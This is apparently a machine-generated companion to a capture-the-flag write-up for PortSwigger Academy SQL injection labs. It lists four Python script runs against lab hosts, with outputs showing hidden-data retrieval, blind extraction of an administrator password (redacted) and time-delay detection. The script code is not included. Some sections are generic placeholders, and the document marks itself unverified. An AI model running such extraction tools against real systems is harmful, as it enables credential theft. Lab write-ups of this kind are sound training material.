# SQL Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B538E73A387C1543`
> Repository: nonickid/learnstuff
> Original path: Port_Swigger_Academy/SQL_Injection/README.md
> Source: https://github.com/nonickid/learnstuff/blob/641197d33637a3cd9812c5437a2e68bfdfa947c6/Port_Swigger_Academy/SQL_Injection/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for SQL Injection.

## Concept

Reproduce the documented solution for SQL Injection and recover the flag.

## Objective

Reproduce the documented solution for SQL Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
python where_sql_injection_hidden_data.py https://acf71f921e03f347807402610012004b.web-security-academy.net
High-End Gift Wrapping
Conversation Controlling Lemon
...
...
...
The Bucket of Doom
Folding Gadgets
ZZZZZZ Bed - Your New Home Office
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
python3 blind_sql_conditional_response.py https://aca11f2a1e76b68e80af965200bf0092.web-security-academy.net
 Checking users table: True
 Checking Administrator account: True
 Checking password length: 20
 Extracting Admin password: <REDACTED_SECRET>
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
python blind_sql_injection_conditional_errors.py https://accf1fb81eb3ffbe80ab1379003a0078.web-security-academy.net
Checking users table: True
Checking Administrator account: True
Checking password length: 20
Extracting Admin password: <REDACTED_SECRET>
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
python blind_sql_injection_time_delay_test.py https://ac521fdc1ea4123980d0baf50078008e.web-security-academy.net
SQL Time Delay Injection detected
```

## Source

- Repository: `nonickid/learnstuff`
- Path: `Port_Swigger_Academy/SQL_Injection/README.md`
- Commit: `641197d33637a3cd9812c5437a2e68bfdfa947c6`
- URL: https://github.com/nonickid/learnstuff/blob/641197d33637a3cd9812c5437a2e68bfdfa947c6/Port_Swigger_Academy/SQL_Injection/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
